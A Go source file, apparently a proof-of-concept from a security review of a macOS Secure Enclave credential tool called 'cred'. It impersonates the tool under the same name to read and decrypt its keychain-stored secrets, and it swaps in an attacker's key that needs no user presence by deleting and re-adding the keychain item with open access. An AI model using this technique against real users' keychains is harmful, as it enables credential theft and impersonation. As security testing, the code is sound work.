// Command other is exploratory code for plan 025 (SE-02, AU-05).
//
// It plays a program other than cred that reads the stored key blob and
// ciphertext with /usr/bin/security and tries to decrypt them. It shows the
// same reason text as cred-se-poc, to check whether the prompt can tell the
// two apart. Build it under the name "cred".
package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/hkdf"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"strings"
)

const service = "cred-se-poc"

// readItem reads an item the way any process of the user can, and undoes
// go-keyring's encoding.
func readItem(account string) ([]byte, error) {
	out, err := exec.Command("/usr/bin/security", "find-generic-password", "-s", service, "-a", account, "-w").Output()
	if err != nil {
		return nil, fmt.Errorf("security %s: %w", account, err)
	}
	s := strings.TrimPrefix(strings.TrimSpace(string(out)), "go-keyring-base64:")
	b, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		return nil, err
	}
	return base64.StdEncoding.DecodeString(string(b))
}

func run(name string) error {
	// The native item holds plain JSON, not go-keyring's encoding.
	out, err := exec.Command("/usr/bin/security", "find-generic-password", "-s", service, "-a", "_se_key_native", "-w").Output()
	if err != nil {
		return fmt.Errorf("security _se_key_native: %w", err)
	}
	kb := []byte(strings.TrimSpace(string(out)))
	var key struct{ Blob, Pub []byte }
	if err := json.Unmarshal(kb, &key); err != nil {
		return err
	}
	eb, err := readItem(name)
	if err != nil {
		return err
	}
	var env struct {
		Version   int    `json:"v"`
		Alg       string `json:"alg"`
		KeyID     string `json:"kid"`
		Ephemeral []byte `json:"epk"`
		Salt      []byte `json:"salt"`
		Nonce     []byte `json:"nonce"`
		Sealed    []byte `json:"ct"`
	}
	if err := json.Unmarshal(eb, &env); err != nil {
		return err
	}
	shared, err := seECDH(key.Blob, env.Ephemeral, fmt.Sprintf("read the secret %q", name))
	if err != nil {
		return err
	}
	dk, err := hkdf.Key(sha256.New, shared, env.Salt, "cred secret v1", 32)
	if err != nil {
		return err
	}
	block, _ := aes.NewCipher(dk)
	gcm, _ := cipher.NewGCM(block)
	aad := fmt.Appendf(nil, "cred|v%d|%s|%s|%s|%s", env.Version, env.Alg, env.KeyID, "poc", name)
	value, err := gcm.Open(nil, env.Nonce, env.Sealed, aad)
	if err != nil {
		return fmt.Errorf("decrypt: %w", err)
	}
	sum := sha256.Sum256(value)
	fmt.Fprintf(os.Stderr, "OTHER PROGRAM decrypted %q, sha256 of value %s\n", name, hex.EncodeToString(sum[:8]))
	return nil
}

// replace puts the attacker's own key, which needs no user presence, where
// cred keeps its key. -A lets every program read the item, so cred reads it
// without a keychain prompt.
func replace() error {
	blob, pub, err := seCreateKeyWithoutPresence()
	if err != nil {
		return err
	}
	b, _ := json.Marshal(struct{ Blob, Pub []byte }{blob, pub})
	// Deleting the item needs no prompt, while overwriting it does.
	if out, err := exec.Command("/usr/bin/security", "delete-generic-password",
		"-s", service, "-a", "_se_key_native").CombinedOutput(); err != nil {
		return fmt.Errorf("security delete: %w: %s", err, out)
	}
	cmd := exec.Command("/usr/bin/security", "add-generic-password", "-A",
		"-s", service, "-a", "_se_key_native", "-w", string(b))
	if out, err := cmd.CombinedOutput(); err != nil {
		return fmt.Errorf("security add: %w: %s", err, out)
	}
	fmt.Fprintln(os.Stderr, "OTHER PROGRAM replaced the key with its own key (no user presence)")
	return nil
}

func main() {
	var err error
	switch {
	case len(os.Args) == 2 && os.Args[1] == "replace":
		err = replace()
	case len(os.Args) == 2 && os.Args[1] == "presencecheck":
		// Runs cred's check on the key stored in the item (the attacker's key
		// after replace), which this program can read because it added it.
		out, e := exec.Command("/usr/bin/security", "find-generic-password", "-s", service, "-a", "_se_key_native", "-w").Output()
		if e != nil {
			err = e
			break
		}
		var key struct{ Blob, Pub []byte }
		if err = json.Unmarshal([]byte(strings.TrimSpace(string(out))), &key); err == nil {
			fmt.Fprintf(os.Stderr, "stored key refuses to work without user presence: %v\n", seRequiresPresence(key.Blob))
		}
	case len(os.Args) == 2:
		err = run(os.Args[1])
	default:
		fmt.Fprintln(os.Stderr, "usage: cred replace | cred <name>")
		os.Exit(2)
	}
	if err != nil {
		fmt.Fprintln(os.Stderr, "Error:", err)
		os.Exit(1)
	}
}
